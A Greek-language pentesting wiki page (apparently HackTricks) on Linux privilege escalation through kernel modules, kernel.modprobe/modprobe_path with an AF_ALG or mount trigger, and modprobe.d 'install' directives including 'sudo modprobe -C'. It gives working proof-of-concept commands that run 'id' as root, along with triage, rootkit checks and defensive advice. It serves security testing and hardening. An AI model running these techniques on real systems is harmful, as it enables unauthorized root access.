# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Κατάχρηση αρθρωμάτων πυρήνα και modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Εσφαλμένες ρυθμίσεις αρθρωμάτων πυρήνα και φόρτωσης αρθρωμάτων

Η υποστήριξη αρθρωμάτων πυρήνα αποτελεί τομέα υψηλού αντίκτυπου κατά τον έλεγχο κλιμάκωσης προνομίων στο Linux. Μην θεωρείτε ότι κάθε μήνυμα για ανυπόγραφα αρθρώματα αποτελεί από μόνο του ένδειξη εκμεταλλεύσιμης ευπάθειας· χρησιμοποιήστε το, όμως, για να απαντήσετε σε πρακτικά ερωτήματα.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- Μπορεί ο τρέχων χρήστης να φορτώσει αρθρώματα μέσω `sudo`, δυνατοτήτων ή μιας εγγράψιμης διαδρομής βοηθητικού προγράμματος;
- Είναι ακόμη ενεργή η φόρτωση αρθρωμάτων;
- Είναι απενεργοποιημένη η επιβολή υπογραφής αρθρωμάτων;
- Είναι εγγράψιμοι οι κατάλογοι αρθρωμάτων, τα αρχεία αρθρωμάτων ή οι διαδρομές ρυθμίσεων του `modprobe.d`;<sup>[[16]](#references)</sup>
- Μπορούν να διαβαστούν τα αρχεία καταγραφής του πυρήνα για να επιβεβαιωθεί τι συνέβη;

Η γρήγορη διαλογή ξεκινά με τους ακόλουθους ελέγχους κατάστασης αρθρωμάτων, υπογραφών, καταγραφής και δέντρου αρθρωμάτων.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- Η τιμή `modules_disabled=1` σημαίνει ότι δεν είναι δυνατή ούτε η φόρτωση ούτε η εκφόρτωση αρθρωμάτων, ενώ η τιμή δεν μπορεί να επανέλθει σε `0` πριν από την επανεκκίνηση.<sup>[[1]](#references)</sup>
- Η τιμή `module.sig_enforce=1` στη γραμμή εντολών του πυρήνα ή η ρύθμιση `CONFIG_MODULE_SIG_FORCE=y` απαιτεί έγκυρα υπογεγραμμένα αρθρώματα· διαφορετικά, ενδέχεται να φορτωθούν ανυπόγραφα αρθρώματα και να επισημανθεί ο πυρήνας ως τροποποιημένος.<sup>[[2]](#references)</sup>
- Η τιμή `dmesg_restrict=0` δεν επιβάλλει κανέναν περιορισμό στο `dmesg`· όταν είναι `1`, η πρόσβαση απαιτεί `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Οι εγγράψιμες διαδρομές κάτω από το `/lib/modules/$(uname -r)/` είναι επικίνδυνες, επειδή το `modprobe` αναζητά σε αυτό το δέντρο και στα δεδομένα εξαρτήσεών του κατά τη φόρτωση αρθρωμάτων.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Φόρτωση αρθρώματος και ανάγνωση εξόδου του πυρήνα

Αν έχετε νόμιμη άδεια να φορτώσετε ένα τοπικό άρθρωμα, το `insmod` εισάγει το ακριβές αρχείο `.ko` που παρέχετε. Η συνάρτηση init του αρθρώματος εκτελείται κατά τη φόρτωσή του και τα μηνύματα που εγγράφονται με `printk()` καταλήγουν στην ενδιάμεση μνήμη καταγραφής του πυρήνα, η οποία συνήθως διαβάζεται με `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Μια ελάχιστη ροή εργασίας ελέγχου χρησιμοποιεί το `modinfo` για την επιθεώρηση μεταδεδομένων, τα `insmod` και `rmmod` για τη φόρτωση και την αφαίρεση ενός αρθρώματος, το `lsmod` για την επιβεβαίωση της κατάστασης φόρτωσης και το `dmesg` για την εξέταση των αρχείων καταγραφής του πυρήνα.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Αν η εντολή `sudo -l` επιτρέπει τα `insmod`, `modprobe` ή ένα περιτύλιγμα γύρω από αυτά, αντιμετωπίστε το ως κρίσιμο εύρημα: η `sudo -l` εμφανίζει τα δικαιώματα του χρήστη που την εκτελεί και για τη φόρτωση αρθρώματος πυρήνα απαιτείται `CAP_SYS_MODULE`. Ανατρέξτε στις [δυνατότητες του Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) για άμεσες διαδρομές μέσω δυνατοτήτων.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>Εκτέλεση του `insmod` με sudo

Ένας κανόνας sudo που επιτρέπει σε έναν χρήστη να εκτελεί το `insmod` δεν είναι συγκρίσιμος με την άδεια χρήσης ενός συνήθους βοηθητικού εργαλείου διαχείρισης. Ο κώδικας αρχικοποίησης του αρθρώματος εκτελείται κατά την εισαγωγή του, επομένως το πρακτικό ερώτημα του ελέγχου είναι αν ο χρήστης μπορεί να επιλέξει ή να τροποποιήσει το άρθρωμα που θα φορτωθεί.<sup>[[3]](#references)</sup>

Η ακόλουθη γενική ροή ελέγχου επαναλαμβάνει για ένα υποψήφιο άρθρωμα τους ελέγχους επιθεώρησης, φόρτωσης, κατάστασης, καταγραφής και αφαίρεσης.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Αν ο χρήστης μπορεί να παρέχει αυθαίρετο αρχείο `.ko`, ο κανόνας πρέπει να αντιμετωπίζεται ως πλήρης παραβίαση του συστήματος σε μια εξουσιοδοτημένη αξιολόγηση. Μια ασφαλέστερη επιχειρησιακή πρακτική είναι να αποφεύγεται η ανάθεση δικαιώματος φόρτωσης αρθρωμάτων μέσω sudo· αν αυτό είναι αναπόφευκτο, περιορίστε την ακριβή διαδρομή, τον ιδιοκτήτη, τα δικαιώματα, την πολιτική υπογραφής και τη διαδικασία αφαίρεσης.<sup>[[3]](#references)[[10]](#references)</sup>

Παρακάτω παρουσιάζονται μια ελάχιστη πηγή και ένα Makefile για ένα ακίνδυνο μοτίβο δημιουργίας μονάδας σε ελεγχόμενο εργαστήριο· η μορφή `make -C /lib/modules/$(uname -r)/build M=$PWD` ακολουθεί την τεκμηριωμένη ροή εργασίας kbuild του πυρήνα για εξωτερικές μονάδες.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Κάντε μεταγλώττιση και φόρτωση μόνο σε εξουσιοδοτημένο εργαστήριο· το kbuild δημιουργεί την εξωτερική μονάδα, ενώ οι εντολές φόρτωσης/αφαίρεσης καλούν τις διεπαφές μονάδων του πυρήνα.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Έλεγχοι κατάχρησης των `kernel.modprobe` / `modprobe_path`

Το `kernel.modprobe` ορίζει το βοηθητικό πρόγραμμα χώρου χρήστη που εκτελεί ο πυρήνας για αιτήματα αυτόματης φόρτωσης μονάδων· αυτό το sysctl επηρεάζει την αυτόματη φόρτωση, όχι τη ρητή εισαγωγή μονάδων. Αν ένας εισβολέας μπορεί να το αλλάξει ώστε να δείχνει σε εκτελέσιμο αρχείο με δυνατότητα εγγραφής και να προκαλέσει αίτημα μονάδας, αυτό το βοηθητικό πρόγραμμα γίνεται διαδρομή εκτέλεσης κώδικα με αυξημένα προνόμια. Η ρύθμισή του σε κενή συμβολοσειρά απενεργοποιεί τα αιτήματα αυτόματης φόρτωσης· αν ισχύει `CONFIG_STATIC_USERMODEHELPER=y`, μια μη κενή τιμή παρακάμπτεται από τη στατική διαδρομή βοηθητικού προγράμματος που έχει ενσωματωθεί κατά τη μεταγλώττιση.<sup>[[1]](#references)</sup>

Ελέγξτε την τρέχουσα διαδρομή του βοηθητικού προγράμματος μέσω της διεπαφής sysctl του πυρήνα και εξετάστε τον ιδιοκτήτη και τα δικαιώματα του στόχου.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Ελέγξτε αν μπορούν να επηρεαστούν το sysctl, οι κανόνες sudo που έχουν εκχωρηθεί ή οι δυνατότητες αρχείων.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Το παρακάτω μοτίβο αποκλειστικά για εργαστήριο αλλάζει τη διαδρομή του βοηθητικού προγράμματος και προκαλεί ένα τεκμηριωμένο αίτημα αυτόματης φόρτωσης μονάδας· χρησιμοποιήστε το μόνο σε απομονωμένο, εξουσιοδοτημένο σύστημα.<sup>[[1]](#references)</sup>

Σε σύγχρονους πυρήνες Linux, μην χρησιμοποιείτε ένα άγνωστο εκτελέσιμο ως γενικό έναυσμα: η παλαιότερη αυτόματη φόρτωση μονάδων για προσαρμοσμένες μορφές δυαδικών αρχείων αφαιρέθηκε στο Linux 6.14, ενώ η τεκμηρίωση του πυρήνα αναφέρει έναν άγνωστο τύπο συστήματος αρχείων ως διαδρομή αιτήματος αυτόματης φόρτωσης μονάδας.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Σε ενισχυμένα συστήματα, αυτό θα πρέπει να αποτυγχάνει όταν τα δικαιώματα εμποδίζουν μη προνομιούχους χρήστες να γράψουν στο `kernel.modprobe`, η διαδρομή του βοηθητικού προγράμματος δεν επιτρέπει εγγραφή ή η αυτόματη φόρτωση μονάδων είναι απενεργοποιημένη.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Μη προνομιούχο έναυσμα αυτόματης φόρτωσης μέσω AF_ALG

Το παραπάνω έναυσμα συστήματος αρχείων χρησιμοποιεί το προνομιούχο `mount`.<sup>[[1]](#references)</sup> Όπου υπάρχουν διαθέσιμα AF_ALG sockets, ένας μη προνομιούχος χρήστης μπορεί αντί γι' αυτό να συνδέσει ένα σε έναν τύπο που σκόπιμα δεν υπάρχει.<sup>[[17]](#references)[[18]](#references)</sup> Στη συνέχεια, το `alg_bind()` ζητά το `algif-<type>` μέσω του `request_module()`, το οποίο καλεί το ρυθμισμένο βοηθητικό πρόγραμμα μονάδων.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Αυτό εξακολουθεί να λειτουργεί μετά την αφαίρεση, στο Linux 6.14, της παλαιότερης αυτόματης φόρτωσης για άγνωστες μορφές δυαδικών αρχείων αυτόματης φόρτωσης.<sup>[[11]](#references)[[17]](#references)</sup> Η αποτυχία του `bind()` είναι αναμενόμενη, επειδή ο τύπος δεν υπάρχει· ελέγξτε την παρενέργεια του βοηθητικού προγράμματος και όχι την τιμή επιστροφής του socket.<sup>[[17]](#references)[[18]](#references)</sup>

Σε εξουσιοδοτημένο εργαστήριο, ρυθμίστε πρώτα το ελεγχόμενο βοηθητικό πρόγραμμα ή τον κανόνα `modprobe.d` και, στη συνέχεια, προκαλέστε ένα αίτημα χωρίς `sudo` ή `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Η Python 3.6+ δέχεται πλειάδα σύνδεσης AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Αυτή η διαδρομή απαιτεί ένα λειτουργικό socket AF_ALG και μη κενό `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> Σε πυρήνες με `/proc/sys/crypto/af_alg_restrict`, η τιμή `2` απενεργοποιεί τη δημιουργία socket AF_ALG· η τιμή `1` περιορίζει τους αλγορίθμους, αλλά δεν εμποδίζει το αίτημα για ανύπαρκτο τύπο στο `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> Ένα LSM μπορεί να απορρίψει το αίτημα μονάδας πριν κληθεί το βοηθητικό πρόγραμμα.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Ρυθμίσεις `modprobe.d` με δυνατότητα εγγραφής και `sudo modprobe -C`

Πριν επιλύσει μια μονάδα, το `modprobe` διαβάζει αρχεία `.conf` από καταλόγους ρυθμίσεων όπως οι `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` και `/lib/modprobe.d`, με σειρά προτεραιότητας. Ένα αρχείο με το ίδιο όνομα σε κατάλογο υψηλότερης προτεραιότητας επισκιάζει το αρχείο χαμηλότερης προτεραιότητας. Το σημαντικότερο είναι ότι μια οδηγία `install <module> <command>` εκτελεί μια αυθαίρετη εντολή κελύφους **αντί να** εισαγάγει αυτή τη μονάδα. Επομένως, μια διαδρομή ρυθμίσεων με δυνατότητα εγγραφής μπορεί να οδηγήσει σε καθυστερημένη εκτέλεση εντολών με τα διαπιστευτήρια ενός μεταγενέστερου προνομιούχου χρήστη που καλεί το `modprobe`· η επιβολή υπογραφών μονάδων του πυρήνα δεν πιστοποιεί αυτή την εντολή χώρου χρήστη.<sup>[[16]](#references)</sup>

Ελέγξτε τα δικαιώματα καταλόγων και αρχείων και, στη συνέχεια, εξετάστε την ενεργή διαμόρφωση. Το `modprobe -n -v` είναι ασφαλές για τον έλεγχο της επίλυσης, επειδή η λειτουργία προσομοίωσης δεν εισάγει το άρθρωμα ούτε εκτελεί εντολή `install`/`remove`. Προτιμήστε το `modprobe -c` αντί της παρωχημένης σύνταξης `--showconfig`, την οποία η τρέχουσα τεκμηρίωση του kmod χαρακτηρίζει προς κατάργηση μετά το kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Ένας απεριόριστος κανόνας sudo για το `modprobe` είναι εκμεταλλεύσιμος ακόμη κι αν αυθαίρετα αρχεία `.ko` δεν περνούν την επαλήθευση υπογραφής: το `-C` επιλέγει έναν κατάλογο διαμόρφωσης που ελέγχεται από τον εισβολέα, από τον οποίο η διεργασία που εκκινεί το sudo μπορεί να εκτελέσει μια εντολή `install`.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Αν ένας κατάλογος `modprobe.d` ορατός στον βοηθητικό μηχανισμό του πυρήνα είναι εγγράψιμος, το ίδιο [ερέθισμα αυτόματης φόρτωσης AF_ALG](#unprivileged-af_alg-autoload-trigger) μπορεί να εκτελέσει αμέσως μια οδηγία `install algif-htprobe`, χωρίς να περιμένει να καλέσει το `modprobe` κάποιος διαχειριστής.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Για ένα εξουσιοδοτημένο εργαστήριο, τοποθετήστε μια ακίνδυνη εντολή-δείκτη σε ένα εγγράψιμο αρχείο `.conf`, επιβεβαιώστε την επίλυση με το `modprobe -n -v algif-htprobe` και, στη συνέχεια, εκτελέστε το παραπάνω ερέθισμα.<sup>[[8]](#references)[[16]](#references)</sup> Τα `modules_disabled=1` και η επιβολή υπογραφών αρθρωμάτων εμποδίζουν την εισαγωγή αρθρωμάτων, όχι όμως αυτήν την εντολή `install` στον χώρο χρήστη· μια κενή τιμή `kernel.modprobe` ή ένας αποκλεισμένος δίαυλος AF_ALG αποτρέπει πράγματι αυτήν τη διαδρομή αυτόματης φόρτωσης.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Για τον μετριασμό του κινδύνου, μην παραχωρείτε μέσω sudo δικαίωμα εκτέλεσης του `modprobe` χωρίς περιορισμούς ορισμάτων, διατηρείτε κάθε κατάλογο διαμόρφωσης υπό την κυριότητα του root και μη εγγράψιμο, και ελέγχετε για μη αναμενόμενες οδηγίες `install`/`remove`. Όταν μια έμπιστη διαχειριστική διαδικασία χρειάζεται να παρακάμψει τέτοιες οδηγίες για ένα άρθρωμα, το `modprobe --ignore-install` τις αγνοεί για το συγκεκριμένο άρθρωμα, αλλά οι εξαρτήσεις μπορεί να έχουν δικές τους εντολές.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Έλεγχος εγγράψιμου `/lib/modules`

Οι εγγράψιμοι κατάλογοι αρθρωμάτων μπορεί να επιτρέψουν αντικατάσταση αρθρωμάτων, εισαγωγή κακόβουλων αρθρωμάτων ή κατάχρηση της αυτόματης φόρτωσης, ανάλογα με τον τρόπο μεταγενέστερης κλήσης του `modprobe`· το `modprobe` αναζητά στο `/lib/modules/$(uname -r)` και χρησιμοποιεί τα δεδομένα εξαρτήσεών του κατά την επίλυση αρθρωμάτων.<sup>[[8]](#references)</sup>

Ελέγξτε για εγγράψιμα αρχεία αρθρωμάτων και μεταδεδομένα εξαρτήσεων/ψευδωνύμων στο δέντρο αρθρωμάτων της ενεργής έκδοσης του πυρήνα.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Αν εντοπίσετε εγγράψιμο περιεχόμενο αρθρωμάτων, εξετάστε πώς το `modprobe` επιλύει τις εξαρτήσεις και πώς το `modinfo` αναφέρει τα μεταδεδομένα των αρθρωμάτων.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Αμυντικές σημειώσεις:

- Διατηρείτε το `/lib/modules` υπό την κυριότητα του `root:root` και μη εγγράψιμο από τους χρήστες.<sup>[[8]](#references)</sup>
- Ορίστε το `kernel.modules_disabled=1` μετά την εκκίνηση, όπου αυτό είναι λειτουργικά εφικτό.<sup>[[1]](#references)</sup>
- Επιβάλλετε την υπογραφή αρθρωμάτων σε συστήματα που απαιτούν φορτώσιμα αρθρώματα.<sup>[[2]](#references)</sup>
- Παρακολουθείτε εγγραφές στα `/proc/sys/kernel/modprobe`, `/lib/modules` και στους καταλόγους διαμόρφωσης `modprobe.d`, καθώς και μη αναμενόμενη εκτέλεση των `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Διαλογή περιστατικών rootkit βασισμένων σε αρθρώματα

Ένα κακόβουλο άρθρωμα μπορεί να παρεμβαίνει σε κλήσεις συστήματος, στις όψεις του VFS ή του `/proc`, στις διαδρομές δικτύου ή στους ελέγχους διαπιστευτηρίων, ώστε να αποκρύπτει διεργασίες και αρχεία, να ανακατευθύνει την κίνηση ή να υποκλέπτει μυστικά. Μπορεί επίσης να αφαιρέσει τον εαυτό του από τη λίστα αρθρωμάτων που εμφανίζει το `lsmod`. Η μονιμότητα μπορεί να προκύψει από ψευδώνυμα ή κανόνες install στο `modprobe.d`, από το `/etc/modules-load.d`, από μια μονάδα systemd, από περιεχόμενο initramfs ή από αντικατάσταση ενός νόμιμου αρχείου `.ko`. Ένα κανονικό αποτέλεσμα του `lsmod` αποτελεί χρήσιμο τεκμήριο, αλλά ένας συμβιβασμός σε επίπεδο πυρήνα μπορεί να καταστήσει αναξιόπιστες τις λίστες που παρέχει ο πυρήνας. Συσχετίστε τα φορτωμένα αρθρώματα, τα αρχεία στον δίσκο, τη διαμόρφωση εκκίνησης, τα αρχεία καταγραφής φόρτωσης αρθρωμάτων και την έμπιστη εξωτερική τηλεμετρία.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Εξετάστε για απρόσμενα ονόματα λειτουργικών μονάδων, διαδρομές, εξαρτήσεις, υπογραφές και χρόνους φόρτωσης. Οι ενδείξεις taint του πυρήνα και τα μηνύματα για ανυπόγραφες λειτουργικές μονάδες είναι στοιχεία προς διερεύνηση, όχι απόδειξη ύπαρξης rootkit. Αν υπάρχει υποψία για rootkit, συλλέξτε στοιχεία από έμπιστο είδωλο ή περιβάλλον ανάκτησης προτού βασιστείτε σε ζωντανή έξοδο του πυρήνα. Η σελίδα [αξιολόγησης ευπαθειών του πυρήνα](kernel-vulnerability-assessment.md) καλύπτει την έκθεση μέσω ρυθμίσεων και διαγνωστικών, συμπεριλαμβανομένων των tracefs και των δεσμευμένων αντικειμένων BPF.



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Τεκμηρίωση για το /proc/sys/kernel/ — Τεκμηρίωση του πυρήνα Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Μηχανισμός υπογραφής λειτουργικών μονάδων πυρήνα — Τεκμηρίωση του πυρήνα Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Βασικά στοιχεία προγραμμάτων οδήγησης — Τεκμηρίωση του πυρήνα Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Καταγραφή μηνυμάτων με το printk — Τεκμηρίωση του πυρήνα Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Δημιουργία εξωτερικών λειτουργικών μονάδων — Τεκμηρίωση του πυρήνα Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Συγχώνευση ετικέτας 'execve-v6.14-rc1' — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Αναβίωση της τεχνικής modprobe_path: Παράκαμψη της ενημέρωσης κώδικα search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Σύνδεση AF_ALG και αίτημα λειτουργικής μονάδας — Πηγαίος κώδικας πυρήνα Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Κλήση βοηθητικού προγράμματος λειτουργικών μονάδων — Πηγαίος κώδικας πυρήνα Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Τεκμηρίωση Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Τεκμηρίωση πυρήνα Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
